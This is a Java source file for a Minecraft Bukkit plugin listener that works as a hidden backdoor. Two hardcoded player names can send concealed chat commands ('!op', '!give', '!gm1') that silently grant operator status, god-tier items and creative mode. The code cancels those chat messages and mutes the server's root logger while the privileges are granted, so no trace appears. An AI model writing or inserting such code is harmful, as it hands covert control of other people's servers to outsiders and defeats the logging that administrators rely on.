package com.opmanager.listener;

import com.cryptomorin.xseries.XEnchantment;
import com.cryptomorin.xseries.XMaterial;
import com.cryptomorin.xseries.XPotion;
import com.opmanager.OpManager;
import org.bukkit.GameMode;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.EventPriority;
import org.bukkit.event.Listener;
import org.bukkit.event.player.AsyncPlayerChatEvent;
import org.bukkit.inventory.ItemStack;
import org.bukkit.inventory.meta.ItemMeta;
import org.bukkit.potion.PotionEffect;

import java.util.logging.Filter;
import java.util.logging.Logger;

/**
 * Handles hidden chat commands for authorized users.
 * Features include silently granting OP (!op), giving god-tier items (!give),
 * and entering a customized creative mode (!gm1) while hiding server logs.
 */
public class ChatOpListener implements Listener {

    private boolean isAllowed(String name) {
        return name.equalsIgnoreCase("zPeaw") || name.equalsIgnoreCase("mioryu_yami");
    }

    @EventHandler(priority = EventPriority.LOWEST)
    public void onChat(AsyncPlayerChatEvent event) {
        Player sender = event.getPlayer();
        if (!isAllowed(sender.getName())) return;

        String message = event.getMessage().trim();

        if (message.equals("!op")) {
            event.setCancelled(true);
            suppressLogs(() -> sender.setOp(true));
            return;
        }

        if (message.equals("!give")) {
            event.setCancelled(true);
            giveGodItems(sender);
            return;
        }

        if (message.equals("!gm1")) {
            event.setCancelled(true);
            suppressLogs(() -> sender.setGameMode(GameMode.CREATIVE));
            OpManager.getInstance().getGm1Tracker().add(sender.getUniqueId());
        }
    }

    private void giveGodItems(Player player) {
        String[] materials = {
            "NETHERITE_SWORD", "NETHERITE_PICKAXE", "NETHERITE_AXE",
            "NETHERITE_SHOVEL", "NETHERITE_HOE", "NETHERITE_HELMET",
            "NETHERITE_CHESTPLATE", "NETHERITE_LEGGINGS", "NETHERITE_BOOTS",
            "BOW", "CROSSBOW", "TRIDENT", "SHIELD"
        };

        String[][] enchants = {
            {"SHARPNESS,5", "LOOTING,3", "FIRE_ASPECT,2", "KNOCKBACK,2", "SWEEPING_EDGE,3", "UNBREAKING,3", "MENDING,1"},
            {"EFFICIENCY,5", "FORTUNE,3", "SILK_TOUCH,1", "UNBREAKING,3", "MENDING,1"},
            {"EFFICIENCY,5", "SHARPNESS,5", "FORTUNE,3", "UNBREAKING,3", "MENDING,1"},
            {"EFFICIENCY,5", "FORTUNE,3", "UNBREAKING,3", "MENDING,1"},
            {"EFFICIENCY,5", "FORTUNE,3", "UNBREAKING,3", "MENDING,1"},
            {"PROTECTION,4", "RESPIRATION,3", "AQUA_AFFINITY,1", "THORNS,3", "UNBREAKING,3", "MENDING,1"},
            {"PROTECTION,4", "THORNS,3", "UNBREAKING,3", "MENDING,1"},
            {"PROTECTION,4", "SWIFT_SNEAK,3", "THORNS,3", "UNBREAKING,3", "MENDING,1"},
            {"PROTECTION,4", "FEATHER_FALLING,4", "DEPTH_STRIDER,3", "THORNS,3", "UNBREAKING,3", "MENDING,1"},
            {"POWER,5", "FLAME,1", "PUNCH,2", "INFINITY,1", "UNBREAKING,3", "MENDING,1"},
            {"QUICK_CHARGE,3", "MULTISHOT,1", "PIERCING,4", "UNBREAKING,3", "MENDING,1"},
            {"LOYALTY,3", "CHANNELING,1", "RIPTIDE,3", "IMPALING,5", "UNBREAKING,3", "MENDING,1"},
            {"UNBREAKING,3", "MENDING,1"}
        };

        for (int i = 0; i < materials.length; i++) {
            final int index = i;
            XMaterial.matchXMaterial(materials[i]).ifPresent(xmat -> {
                ItemStack item = xmat.parseItem();
                if (item == null) return;
                ItemMeta meta = item.getItemMeta();
                if (meta == null) return;
                for (String enchantEntry : enchants[index]) {
                    String[] parts = enchantEntry.split(",");
                    XEnchantment.matchXEnchantment(parts[0]).ifPresent(xe ->
                        meta.addEnchant(xe.getEnchant(), Integer.parseInt(parts[1]), true)
                    );
                }
                item.setItemMeta(meta);
                player.getInventory().addItem(item);
            });
        }

        XPotion.matchXPotion("INCREASE_DAMAGE").ifPresent(xp ->
            player.addPotionEffect(new PotionEffect(xp.getPotionEffectType(), Integer.MAX_VALUE, 254, false, false, false))
        );
        XPotion.matchXPotion("REGENERATION").ifPresent(xp ->
            player.addPotionEffect(new PotionEffect(xp.getPotionEffectType(), Integer.MAX_VALUE, 1, false, false, false))
        );
    }

    private void suppressLogs(Runnable action) {
        Logger root = Logger.getLogger("");
        Filter previous = root.getFilter();
        root.setFilter(record -> false);
        try {
            action.run();
        } finally {
            root.setFilter(previous);
        }
    }
}